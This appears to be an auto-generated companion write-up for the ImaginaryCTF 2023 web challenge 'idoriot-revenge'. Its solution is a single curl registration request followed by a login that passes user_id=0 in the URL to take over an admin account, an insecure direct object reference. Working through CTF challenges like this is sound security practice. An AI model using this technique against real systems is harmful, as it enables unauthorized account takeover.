# idoriot-revenge

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-3E7BC58E3D617837`
> Repository: ImaginaryCTF/ImaginaryCTF-2023-Challenges
> Original path: Web/idoriot-revenge/README.md
> Source: https://github.com/ImaginaryCTF/ImaginaryCTF-2023-Challenges/blob/4a1b779026c3b69a71bef1c8c29eb2e9f8dbee7e/Web/idoriot-revenge/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** ImaginaryCTF 2023 Challenges
**Difficulty:** 

## Description

The idiot who made it, made it so bad that the first version was super easy. It was changed to fix it.

## Concept

The idiot who made it, made it so bad that the first version was super easy. It was changed to fix it.

## Objective

Reproduce the documented solution for idoriot-revenge and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Solution

## Tools

curl

## Phases

### exploitation: Solution

curl -iL 'http://2023.imaginaryctf.org/idoriot/register.php' -X POST -H 'Content-Type: application/x-www-form-urlencoded' --data-raw 'username=aaaaaaadminaaaa&password=<REDACTED_SECRET>' now log in as aaaaaaadminaaaa:somethingelse and pass the url parameter http://2023.imaginaryctf.org/idoriot/login.php?user_id=0

## Source

- Repository: `ImaginaryCTF/ImaginaryCTF-2023-Challenges`
- Path: `Web/idoriot-revenge/README.md`
- Commit: `4a1b779026c3b69a71bef1c8c29eb2e9f8dbee7e`
- URL: https://github.com/ImaginaryCTF/ImaginaryCTF-2023-Challenges/blob/4a1b779026c3b69a71bef1c8c29eb2e9f8dbee7e/Web/idoriot-revenge/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
